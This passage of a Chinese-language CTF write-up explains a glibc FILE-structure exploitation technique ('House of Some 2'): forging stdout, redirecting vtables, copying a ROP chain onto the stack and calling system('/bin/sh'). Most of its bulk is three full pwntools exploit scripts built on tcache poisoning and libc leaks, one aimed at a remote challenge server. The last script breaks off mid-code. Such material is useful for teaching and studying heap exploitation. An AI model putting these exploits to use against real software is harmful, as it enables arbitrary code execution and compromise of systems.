  _IO_JUMPS_FILE_plus (fp) = &_IO_wfile_jumps;
fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;
```

而且关注`fp->_wide_data->_wide_vtable`这一句，需要`_wide_data`指向一个可以写的地址，不然这句会报错

PS：这里也可以顺便把`_wide_data`指向伪造的`struct _IO_wide_data`结构，但这需要更大长度的任意写，这题的`0x100`时不够的，而且后面一步也可以写，所以意义不大

最后在`_IO_file_underflow`中调用`read`时，需要`_fileno`为`0`

```c
count = _IO_SYSREAD (fp, fp->_IO_buf_base,
       fp->_IO_buf_end - fp->_IO_buf_base);
```

写的地址是`_IO_2_1_stdout_`，所以`_IO_buf_base`指向`_IO_2_1_stdout_`

写的长度是`_IO_2_1_stdout_`和`struct _IO_wide_data`结构的大小，即`0x1c8`，所以`_IO_buf_end`设置为`_IO_buf_base + 0x1c8`

参考的`payload`：

```python
payload1 = flat({
    0x00: 0x8000,                                   # _IO_USER_LOCK > disable lock
    0x38: libc_stdout,                              # _IO_buf_base  > read buf
    0x40: libc_stdout + 0x1c8,                      # _IO_buf_end   > read nbytes 0x1c8,
                                                    #                  size of _IO_FILE_plus + _IO_wide_data
    0x70: 0,                                        # _fileno       > read fd, stdin
    0xa0: libc_stdout + 0x100,                      # _wide_data    > writable address,
                                                    #                  or corrupt in fileops.c:717,
                                                    #                  decide_maybe_mmap: fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;
    0xc0: 0,                                        # _mode < 0
    0xd8: libc_IO_wfile_jumps_maybe_mmap - 0x18,    # vtable
}, filler=b"\x00")
```

## Part.2 第一次循环

控制第一次循环的`payload`在入口的`read`中输入，下面看看要输入些啥

按照上面假设有`canary`的话，第一次循环的目的是为了执行`_IO_default_xsputn`

先来说说用原来题目的`libc`库时的一个问题，还记得在调用`vtable`的函数时都会有一个`IO_validate_vtable`检查

```c
static inline const struct _IO_jump_t *
IO_validate_vtable (const struct _IO_jump_t *vtable)
{
  /* Fast path: The vtable pointer is within the __libc_IO_vtables
     section.  */
  uintptr_t section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables;
  uintptr_t ptr = (uintptr_t) vtable;
  uintptr_t offset = ptr - (uintptr_t) __start___libc_IO_vtables;
  if (__glibc_unlikely (offset >= section_length))
    /* The vtable pointer is not in the expected section.  Use the
       slow path, which will terminate the process if necessary.  */
    _IO_vtable_check ();
  return vtable;
}
```

其中有一步是

```c
uintptr_t section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables
```

在我自己编译`libc`把优化开到`O2`以下时，发现执行这一句的汇编都是

```
lea    rdx, [rip + 0x170dd8]
```

![](./images/02.webp)

这样`rdx`就会被一个`libc`的地址覆盖，在后面执行`_IO_default_xsputn`和`read`的时候就会出问题

看了下偏移，题目用的`libc`估计是`O2`优化，反正偏移跟我自己编的`O2`是一样的

就不能用`House of Some 2`去打了

下面就以我自己`O3`编译的`libc`为例子，看看要怎么打（上面给文件了，反正我也拿不到别的`libc`了）

PS：`Ofast`编译报错，懒得折腾了，逃

在`O3`的`libc`中并没有这一句汇编，所以`IO_validate_vtable`并不会影响`rdx`

但是在`_IO_SYSREAD`之后，执行到`_IO_new_file_underflow`大概的

```c
fp->_IO_read_end += count;
if (count == 0)
  {
    /* If a stream is read to EOF, the calling application may switch active
handles.  As a result, our offset cache would no longer be valid, so
unset it.  */
    fp->_offset = _IO_pos_BAD;
    return EOF;
  }
if (fp->_offset != _IO_pos_BAD)
  _IO_pos_adjust (fp->_offset, count);
```

这个地方，有一句这样的汇编

![](./images/03.webp)

也就是会把`_offset`的值拿给`rdx`

虽然这跟纯血的`House of Some 2`**不太一样**，但起码`rdx`是可控的

PS：如果只关注纯血版本的后面就可以不用看了，不一样的

知道这些不同后就可以来看看`payload`要怎么写了

首先算一下内存布局，上面的`rdx`设置的是`rop`的长度加上`&st`到返回地址的偏移，调了一下，`_IO_file_underflow_maybe_mmap`的返回地址在`&st`的`0xb8`之后

参考 @CSOME 的做法，我可以把`&st`复制到`_IO_2_1_stdout_`上方，这样我就可以在修改栈的时候把`_IO_2_1_stdout_`也一起改了，也就是下面接的是`_IO_2_1_stdout_`，其中`_IO_2_1_stdout_`的大小是`0xe0`，即`struct _IO_FILE_plus`结构的大小

接着还需要伪造`_IO_2_1_stdout_.file._wide_data`，即`struct _IO_wide_data`结构，大小是`0xe8`，我也直接抄的，写在`_IO_2_1_stdout_`后面

PS：其实`_wide_data`主要能写最后的`_wide_vtable`就好了，可以省一点位置，但这里反正`read`大小不限，能抄就直接抄了

也就是我想要的内存分布大概是

```
- count        : copyed from &st
- (count-0xb8) : retn
  0x00         : _IO_2_1_stdout_
+ 0xe0         : fake _IO_wide_data structure
+ 0x1c8        : end
```

然后看`_IO_default_xsputn`，在函数的最后需要绕过干扰

```c
if (more == 0 || _IO_OVERFLOW (f, (unsigned char) *s++) == EOF)
```

根据之前分析，需要

```c
count = _IO_write_end - _IO_write_ptr = rdx
```

再看在`_IO_default_xsputn`里面我想要执行的是

```c
mempcpy(_IO_write_ptr, &st, _IO_write_end - _IO_write_ptr)
```

这里需要复制`rdx`个字节到`&_IO_2_1_stdout_ - rdx`上，所以即

```c
_offset       = rdx
_IO_write_ptr = &_IO_2_1_stdout_ - rdx
_IO_write_end = _IO_write_ptr + rdx
              = &_IO_2_1_stdout_
```

接着看`_wide_data`，这里直接把其中的`_wide_vtable`设置成`libc_IO_wfile_jumps_maybe_mmap`就好，其他的好像都无所谓

最后剩下的和入口的`payload`差不多

需要注意的是，我要`read`的地址是`retn`的位置，即`_IO_file_underflow_maybe_mmap`函数返回地址的位置，也即`&_IO_2_1_stdout_ - rdx + 0xb8`，`read`大小是`0x1c8 - (rdx - 0xb8)`就好，即

```c
_IO_buf_base = &_IO_2_1_stdout_ - rdx + 0xb8
_IO_buf_end  = _IO_buf_base + 0x1c8 - (rdx - 0xb8)
             = &_IO_2_1_stdout_ + 0x1c8
```

参考的`payload`：

```python
offset_retn = 0xb8  # retn of _IO_file_underflow_maybe_mmap
rop = [... ...]
rdx = offset_retn + len(rop) * 8
payload2 = flat({
    0x08: libc_stdout,                          # _IO_read_ptr  > readable address,
                                                #                  or corrupu in fileops:537,
                                                #                  return *(unsigned char *) fp->_IO_read_ptr;
    0x28: libc_stdout - rdx,                    # _IO_write_ptr > memcpy dest
    0x30: libc_stdout,                          # _IO_write_end > memcpy n = rdx
    0x38: libc_stdout - rdx + offset_retn,      # _IO_buf_base  > read buf
    0x40: libc_stdout + 0x1c8,                  # _IO_buf_end   > memcpy n and read nbytes,
                                                #                  size of stack + stdout(_IO_FILE_plus + _IO_wide_data)
    0x70: 0,                                    # _fileno       > read fd, stdin
    0x90: rdx,                                  # _offset       > rdx for O3
    0xa0: libc_stdout + 0xe0,                   # _wide_data    > libc_stdout + 0xe0
    0xc0: 0,                                    # _mode < 0
    0xd8: libc_IO_default_xsputn - 0x90,        # vtable,  0x90 > offset of __stat in _IO_jump_t
    0xe0: {
        0xe0: libc_IO_wfile_jumps_maybe_mmap    # _wide_data->_wide_vtable
    }
}, filler=b"\x00")
```

## Part.3 第二次循环

控制第一次循环的`payload`在第一次循环最后的的`read`中输入，这里是为了执行`_IO_default_xsgetn`

注意在`payload`输入完后，执行`_IO_default_xsgetn`就会把东西复制会栈上，所以写`payload`的时候要顺便把`rop`写上

回顾一下我叠好的内存分布

```
- rdx        : copyed from &st
- (rdx-0xb8) : retn							<= payload start
  0x00       : _IO_2_1_stdout_
+ 0xe0       : fake _IO_wide_data structure
+ 0x1c8      : end
```

`payload`写的位置是从`retn`开始，即`payload`的前`(rdx-0xb8)`个字节是我的`rop`

后面就跟Part.2的差不多，只是里面做的是

```c
mempcpy(&st, _IO_read_ptr, _IO_read_end - _IO_read_ptr)
```

还有需要绕过的是

```c
count = _IO_read_end - _IO_read_ptr = rdx
```

所以需要设置的是

```
_offset      = rdx
_IO_read_ptr = &_IO_2_1_stdout_ - rdx
_IO_read_end = _IO_read_ptr + rdx
             = &_IO_2_1_stdout_
```

另外因为后面的`_IO_SYSREAD`是进不去的，所以`_IO_buf_base`和`_IO_buf_end`也不需要了

参考的`payload`：

```python
payload3 = flat({
    0x00: rop,                                      # retn
    rdx - offset_retn: {
        0x08: libc_stdout - rdx,                    # _IO_read_ptr  > memcpy src
        0x10: libc_stdout,                          # _IO_read_end  > memcpy n = rdx
        0x90: rdx,                                  # _offset       > rdx for O3
        0xa0: libc_stdout + 0xe0,                   # _wide_data    > libc_stdout + 0xe0
        0xc0: 0,                                    # _mode < 0
        0xd8: libc_IO_default_xsgetn - 0x90,        # vtable,  0x90 > offset of __stat in _IO_jump_t
        0xe0: {
            0xe0: libc_IO_wfile_jumps_maybe_mmap    # _wide_data->_wide_vtable
        }
    }
}, filler=b"\x00")
```

## Part.4 rop

最后的`rop`就是常规操作了

理论上我的`rop`是简单的

```
pop rdi
pointer to '/bin/sh\x00'
libc_system
```

但我这样叠的话到`do_system`那里会有一个报错

![](./images/04.webp)

大概意思`xmmword`指令需要参数的地址是`16`字节对齐（即`word`），而因为这时候的栈被我改过，所以这里栈上的地址就没有对齐

解决方法是，在`rop`前面加一句`ret`，往`xmmword`指令的地址加个`8`就好了

即最后的`rop`是

```
0x00: ret
0x08: pop rdi
0x10: pointer to 0x20
0x18: libc_system
0x20: '/bin/sh\x00'
```

# 参考Exp

## 打O3

按上面流程的话，`exp`是：

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.arch = 'amd64'  # for flat
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = True
AUTOGDB = True
DEBUG = True
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./pwn', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./src')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28144)

def add():
    r.sendlineafter(b'Choice: ', b'1')
    sleep(T)

def delete(idx):
    r.sendlineafter(b'Choice: ', b'2')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'Choice: ', b'3')
    r.sendlineafter(b'Idx: \n', str(idx).encode())
    return r.recvuntil(b'\nDone', drop=True)

def edit(idx, content):
    r.sendlineafter(b'Choice: ', b'4')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    #r.sendlineafter(b'Size: ', str(size).encode())
    r.sendlineafter(b'Size: ', str(len(content)).encode())
    r.sendafter(b'Content: ', content)
    sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
add()   # 0
delete(0)
#AUTOGDB and g.execute('b malloc.c:3068') and sleep(T)
heap_base = u64(show(0).ljust(8, b'\x00')) << 12
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr):
    return (heap_base >> 12) ^ ptr

edit(0, '0' * 8)
tcache_key = show(0)[8:]
print(f'{tcache_key.hex() = }')

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
for _ in range(8):
    add()   # 1 - 8
add()   # 9, split top_chunk

for i in range(1, 7+1):
    delete(i)
delete(8)
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
if DEBUG:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x21bcc0   # debug
    libc = ELF('libc-2.34-debug-O3.so')
else:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x1f2cc0
    libc = ELF('libc.so')
print(f'{hex(libc_base) = }')
libc.address = libc_base

AUTOGDB and g.execute('p "house of some 2"') and sleep(T)
libc_stdout = libc.symbols['_IO_2_1_stdout_']

AUTOGDB and g.execute('p _IO_2_1_stderr_') and sleep(T)
'''
  file = {
    ... ...
    _unused2 = '\000' <repeats 19 times>
  },
  vtable = 0x7f27c2b82600 <__GI__IO_file_jumps>     <= +0xd8
}
'''
AUTOGDB and g.execute('hexdump &_IO_2_1_stderr_ 0x100') and sleep(T)
'''
+00c0 0x7f853d9dc740  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  │........│........│ <= stderr.file._unused
+00d0 0x7f853d9dc750  00 00 00 00 00 00 00 00  00 86 9d 3d 85 7f 00 00  │........│...=....│ <= stderr.vtable
+00e0 0x7f853d9dc760  87 28 ad fb 00 00 00 00  e3 c7 9d 3d 85 7f 00 00  │.(......│...=....│ <= stdout
+00f0 0x7f853d9dc770  e3 c7 9d 3d 85 7f 00 00  e3 c7 9d 3d 85 7f 00 00  │...=....│...=....│
'''

assert (libc_stdout - 0x10) & 0b1111 == 0
edit(7, p64(PROTECT_PTR(libc_stdout - 0x10)))   # e->key > stderr.vtable (or - 0x20 to _unused?)
AUTOGDB and g.execute('bins') and sleep(T)

add()   # 10
add()   # 11
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('p &_IO_2_1_stdout_') and sleep(T)

'''
_IO_file_xsputn > _IO_wfile_underflow_maybe_mmap
_IO_file_stat   > _IO_new_file_write
'''
libc_IO_wfile_jumps_maybe_mmap = libc.symbols['_IO_wfile_jumps_maybe_mmap']

# copyed from @csome
# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload1 = flat({
    0x00: 0x8000,                                   # _IO_USER_LOCK > disable lock
    0x38: libc_stdout,                              # _IO_buf_base  > read buf
    0x40: libc_stdout + 0x1c8,                      # _IO_buf_end   > read nbytes 0x1c8,
                                                    #                  size of _IO_FILE_plus + _IO_wide_data
    0x70: 0,                                        # _fileno       > read fd, stdin
    0xa0: libc_stdout + 0x100,                      # _wide_data    > writable address,
                                                    #                  or corrupt in fileops.c:717,
                                                    #                  decide_maybe_mmap: fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;
    0xc0: 0,                                        # _mode < 0
    0xd8: libc_IO_wfile_jumps_maybe_mmap - 0x18,    # vtable
}, filler=b"\x00")
payload1 = flat([0, 0], filler=b"\x00") + payload1  # stderr._unused2 and stderr.vtable

#AUTOGDB and g.execute('b fileops.c:717') and sleep(T)
#AUTOGDB and g.execute('b fileops.c:668') and sleep(T)
edit(11, payload1)
AUTOGDB and g.execute('p _IO_2_1_stdout_') and sleep(T)

libc_IO_str_jumps = libc.symbols['_IO_str_jumps']
libc_IO_default_xsputn = libc_IO_str_jumps + 0x38
libc_IO_default_xsgetn = libc_IO_str_jumps + 0x40

O = 3
if O == 3:
    libc_pop_rdi = libc_base + 0x2dc12
    libc_ret = libc_base + 0x2c718
libc_system = libc.symbols['system']

offset_retn = 0xb8  # retn of _IO_file_underflow_maybe_mmap
rop = [
    libc_ret,   # align to 16 bytes in do_system+338
    libc_pop_rdi, libc_stdout - 0x1c8 + offset_retn + 0x8 * 4,
    libc_system,
    u64(b'/bin/sh\x00')
]
# 0x1c8 > _IO_FILE_plus + _IO_wide_data
#rdx = offset_retn + 0x1c8   # real House of Some 2
rdx = offset_retn + len(rop) * 8

# mempcpy(stdio->_IO_write_ptr, &st, stdout->_IO_buf_end - stdout->_IO_buf_base)
# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload2 = flat({
    0x08: libc_stdout,                          # _IO_read_ptr  > readable address,
                                                #                  or corrupu in fileops:537,
                                                #                  return *(unsigned char *) fp->_IO_read_ptr;
    0x28: libc_stdout - rdx,                    # _IO_write_ptr > memcpy dest
    0x30: libc_stdout,                          # _IO_write_end > memcpy n = rdx
    0x38: libc_stdout - rdx + offset_retn,      # _IO_buf_base  > read buf
    0x40: libc_stdout + 0x1c8,                  # _IO_buf_end   > memcpy n and read nbytes,
                                                #                  size of stack + stdout(_IO_FILE_plus + _IO_wide_data)
    0x70: 0,                                    # _fileno       > read fd, stdin
    0x90: rdx,                                  # _offset       > rdx for O3
    0xa0: libc_stdout + 0xe0,                   # _wide_data    > libc_stdout + 0xe0
    0xc0: 0,                                    # _mode < 0
    0xd8: libc_IO_default_xsputn - 0x90,        # vtable,  0x90 > offset of __stat in _IO_jump_t
    0xe0: {
        0xe0: libc_IO_wfile_jumps_maybe_mmap    # _wide_data->_wide_vtable
    }
}, filler=b"\x00")
#AUTOGDB and g.execute('b fileops.c:668') and sleep(T)
AUTOGDB and g.execute(f'b *{hex(libc_base + 0x95a04)}') and sleep(T)   # memcpy in xsputn
r.send(payload2)

# mempcpy(&st, stdio->_IO_read_ptr, stdout->_IO_buf_end - stdout->_IO_buf_base)
# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload3 = flat({
    #0x00: 0xdeadbeaf,                               # retn
    0x00: rop,                                      # retn
    rdx - offset_retn: {
        0x08: libc_stdout - rdx,                    # _IO_read_ptr  > memcpy src
        0x10: libc_stdout,                          # _IO_read_end  > memcpy n = rdx
        0x90: rdx,                                  # _offset       > rdx for O3
        0xa0: libc_stdout + 0xe0,                   # _wide_data    > libc_stdout + 0xe0
        0xc0: 0,                                    # _mode < 0
        0xd8: libc_IO_default_xsgetn - 0x90,        # vtable,  0x90 > offset of __stat in _IO_jump_t
        0xe0: {
            0xe0: libc_IO_wfile_jumps_maybe_mmap    # _wide_data->_wide_vtable
        }
    }
}, filler=b"\x00")
AUTOGDB and g.execute(f'b *{hex(libc_base + 0x95c79)}') and sleep(T)    # memcpy in xsgetn
AUTOGDB and g.execute(f'b *{hex(libc_base + 0x936a5)}') and sleep(T)    # ret
AUTOGDB and g.execute(f'b *{hex(libc_base + 0x59192)}') and sleep(T)    # system
r.send(payload3)

r.interactive()
r.close()
```

## 没有canary

根据编译情况，`libc`中的函数调用可能会没有`canary`

如果没有`canary`的话，就可以让第一次循环的`_IO_SYSSTAT`指向`_IO_file_read`，直接做栈溢出

调用栈为

```c
// entrance
_IO_puts (const char *str)
>_IO_wfile_underflow_maybe_mmap (stdout)			// loop
==> _IO_file_underflow_maybe_mmap (stdout)
====> decide_maybe_mmap (stdout)
======> write (stdout.file._fileno, &st, ??)		// _IO_SYSSTAT
======> // revert vtable and _wide_vtable
====> _IO_file_underflow (stdout)					// _IO_UNDERFLOW
======> read(0, &_IO_2_1_stdout_, n0)				// modify _wide_vtable
==> _IO_wfile_underflow_maybe_mmap (stdout)		// _IO_WUNDERFLOW
// first loop
====> _IO_file_underflow_maybe_mmap (stdout)
======> decide_maybe_mmap (stdout)
========> _IO_file_read (stdout, &st, rdx)
==========> read(0, &st, rdx)						// read rop to &st
========> // revert vtable and _wide_vtable
======> _IO_file_underflow (stdout)				// _IO_UNDERFLOW
========> 	// set n=0 in read and pass
====> _IO_wfile_underflow_maybe_mmap (stdout)		// _IO_WUNDERFLOW
====> // return to rop
==> rop
```

参考`exp`：

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.arch = 'amd64'  # for flat
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = True
AUTOGDB = True
DEBUG = True
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./pwn', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./src')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28144)

def add():
    r.sendlineafter(b'Choice: ', b'1')
    sleep(T)

def delete(idx):
    r.sendlineafter(b'Choice: ', b'2')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'Choice: ', b'3')
    r.sendlineafter(b'Idx: \n', str(idx).encode())
    return r.recvuntil(b'\nDone', drop=True)

def edit(idx, content):
    r.sendlineafter(b'Choice: ', b'4')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    #r.sendlineafter(b'Size: ', str(size).encode())
    r.sendlineafter(b'Size: ', str(len(content)).encode())
    r.sendafter(b'Content: ', content)
    sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
add()   # 0
delete(0)
#AUTOGDB and g.execute('b malloc.c:3068') and sleep(T)
heap_base = u64(show(0).ljust(8, b'\x00')) << 12
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr):
    return (heap_base >> 12) ^ ptr

edit(0, '0' * 8)
tcache_key = show(0)[8:]
print(f'{tcache_key.hex() = }')

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
for _ in range(8):
    add()   # 1 - 8
add()   # 9, split top_chunk

for i in range(1, 7+1):
    delete(i)
delete(8)
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
if DEBUG:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x21bcc0   # debug
    libc = ELF('libc-2.34-debug-O3.so')
else:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x1f2cc0
    libc = ELF('libc.so')
print(f'{hex(libc_base) = }')
libc.address = libc_base

AUTOGDB and g.execute('p "house of some 2"') and sleep(T)
libc_stdout = libc.symbols['_IO_2_1_stdout_']

AUTOGDB and g.execute('p _IO_2_1_stderr_') and sleep(T)
'''
  file = {
    ... ...
    _unused2 = '\000' <repeats 19 times>
  },
  vtable = 0x7f27c2b82600 <__GI__IO_file_jumps>     <= +0xd8
}
'''
AUTOGDB and g.execute('hexdump &_IO_2_1_stderr_ 0x100') and sleep(T)
'''
+00c0 0x7f853d9dc740  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  │........│........│ <= stderr.file._unused
+00d0 0x7f853d9dc750  00 00 00 00 00 00 00 00  00 86 9d 3d 85 7f 00 00  │........│...=....│ <= stderr.vtable
+00e0 0x7f853d9dc760  87 28 ad fb 00 00 00 00  e3 c7 9d 3d 85 7f 00 00  │.(......│...=....│ <= stdout
+00f0 0x7f853d9dc770  e3 c7 9d 3d 85 7f 00 00  e3 c7 9d 3d 85 7f 00 00  │...=....│...=....│
'''

assert (libc_stdout - 0x10) & 0b1111 == 0
edit(7, p64(PROTECT_PTR(libc_stdout - 0x10)))   # e->key > stderr.vtable (or - 0x20 to _unused?)
AUTOGDB and g.execute('bins') and sleep(T)

add()   # 10
add()   # 11
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('p &_IO_2_1_stdout_') and sleep(T)

'''
_IO_file_xsputn > _IO_wfile_underflow_maybe_mmap
_IO_file_stat   > _IO_new_file_write
'''
libc_IO_wfile_jumps_maybe_mmap = libc.symbols['_IO_wfile_jumps_maybe_mmap']

# copyed from @csome
# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload1 = flat({
    0x00: 0x8000,                                   # _IO_USER_LOCK > disable lock
    0x38: libc_stdout,                              # _IO_buf_base  > read buf
    0x40: libc_stdout + 0x1c8,                      # _IO_buf_end   > read nbytes 0x1c8,
                                                    #                  size of _IO_FILE_plus + _IO_wide_data
    0x70: 0,                                        # _fileno       > read fd, stdin
    0xa0: libc_stdout + 0x100,                      # _wide_data    > writable address,
                                                    #                  or corrupt in fileops.c:717,
                                                    #                  decide_maybe_mmap: fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;
    0xc0: 0,                                        # _mode < 0
    0xd8: libc_IO_wfile_jumps_maybe_mmap - 0x18,    # vtable
}, filler=b"\x00")
payload1 = flat([0, 0], filler=b"\x00") + payload1  # stderr._unused2 and stderr.vtable

#AUTOGDB and g.execute('b fileops.c:668') and sleep(T)
edit(11, payload1)
AUTOGDB and g.execute('p _IO_2_1_stdout_') and sleep(T)

libc_IO_file_jumps = libc.symbols['_IO_file_jumps']
libc_IO_file_read = libc_IO_file_jumps + 0x70

O = 3
if O == 3:
    libc_pop_rdi = libc_base + 0x2dc12
    libc_ret = libc_base + 0x2c718
libc_system = libc.symbols['system']
libc_sh = next(libc.search('/bin/sh'))

offset_retn = 0xb8  # retn from _IO_file_underflow_maybe_mmap to _IO_wfile_underflow_maybe_mmap
rop = [
    libc_ret,       # align to 16 bytes in do_system+338
    libc_pop_rdi, libc_sh,
    libc_system,
]
rop = flat([0] * (offset_retn // 8) + rop, filler=b"\x00")
rdx = len(rop)

# read(stdout->_fileno, &st, rdx)
# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload2 = flat({
    0x08: libc_stdout,                          # _IO_read_ptr  > readable address,
                                                #                  or corrupu in fileops:537,
                                                #                  return *(unsigned char *) fp->_IO_read_ptr;
    0x38: libc_stdout,
    0x40: libc_stdout,                          # _IO_buf_end   > read n = 0,
    0x70: 0,                                    # _fileno       > read fd, stdin
    0x90: rdx,                                  # _offset       > rdx for O3
    0xa0: libc_stdout + 0xe0,                   # _wide_data    > libc_stdout + 0xe0
    0xc0: 0,                                    # _mode < 0
    0xd8: libc_IO_file_read - 0x90,             # vtable,  0x90 > offset of __stat in _IO_jump_t
    0xe0: {
        0xe0: libc_IO_wfile_jumps_maybe_mmap    # _wide_data->_wide_vtable
    }
}, filler=b"\x00")
AUTOGDB and g.execute(f'b *{hex(libc_base + 0x93631)}') and sleep(T)   # read
r.send(payload2)

AUTOGDB and g.execute(f'b *{hex(libc_base + 0x936a5)}') and sleep(T)   # ret
AUTOGDB and g.execute(f'b *{hex(libc_base + 0x59192)}') and sleep(T)    # system
r.send(rop)

r.interactive()
r.close()
```

## 没有_wide_vtable的validate检查

在目前最新版本的`libc-2.41`中其实都还没有`_wide_vtable`的检查，所以其实现在都还能用

如果没有`_wide_vtable`的检查的话，就可以直接把`_wide_vtable`指向我伪造的`struct _IO_jump_t`结构体，然后让`_IO_WUNDERFLOW`指向`one_gadget`或者`system`

这里我用的是调`system`的方法，叠的是

```
- 0x08       : system addr
  0x00       : stdout (_flag = '/bin/sh\x00')
+ 0xe0 + 0xe0: stdout - 0x8 (_wide_vtable)
```

调`one_gadget`的话把`system`改成`one_gadget`地址就好了

PS：本来我是想在入口就叠好这个的，但是执行到`_IO_puts`的`_IO_acquire_lock (stdout)`时，如果`_flag`不设置`_IO_USER_LOCK`的话就会卡住，所以就没办法了，如果调`one_gadget`的话可能可以

参考`exp`：

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.arch = 'amd64'  # for flat
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = True
AUTOGDB = True
DEBUG = True
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./pwn', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./src')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28144)

def add():
    r.sendlineafter(b'Choice: ', b'1')
    sleep(T)

def delete(idx):
    r.sendlineafter(b'Choice: ', b'2')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'Choice: ', b'3')
    r.sendlineafter(b'Idx: \n', str(idx).encode())
    return r.recvuntil(b'\nDone', drop=True)

def edit(idx, content):
    r.sendlineafter(b'Choice: ', b'4')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    #r.sendlineafter(b'Size: ', str(size).encode())
    r.sendlineafter(b'Size: ', str(len(content)).encode())
    r.sendafter(b'Content: ', content)
    sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
add()   # 0
delete(0)
#AUTOGDB and g.execute('b malloc.c:3068') and sleep(T)
heap_base = u64(show(0).ljust(8, b'\x00')) << 12
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr):
    return (heap_base >> 12) ^ ptr

edit(0, '0' * 8)
tcache_key = show(0)[8:]
print(f'{tcache_key.hex() = }')

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
for _ in range(8):
    add()   # 1 - 8
add()   # 9, split top_chunk

for i in range(1, 7+1):
    delete(i)
delete(8)
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
if DEBUG:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x21bcc0   # debug
    libc = ELF('libc-2.34-debug-O3.so')
else:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x1f2cc0
    libc = ELF('libc.so')
print(f'{hex(libc_base) = }')
libc.address = libc_base

AUTOGDB and g.execute('p "house of some 2"') and sleep(T)
libc_stdout = libc.symbols['_IO_2_1_stdout_']

AUTOGDB and g.execute('p _IO_2_1_stderr_') and sleep(T)
'''
  file = {
    ... ...
    _unused2 = '\000' <repeats 19 times>
  },
  vtable = 0x7f27c2b82600 <__GI__IO_file_jumps>     <= +0xd8
}
'''
AUTOGDB and g.execute('hexdump &_IO_2_1_stderr_ 0x100') and sleep(T)
'''
+00c0 0x7f853d9dc740  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  │........│........│ <= stderr.file._unused
+00d0 0x7f853d9dc750  00 00 00 00 00 00 00 00  00 86 9d 3d 85 7f 00 00  │........│...=....│ <= stderr.vtable
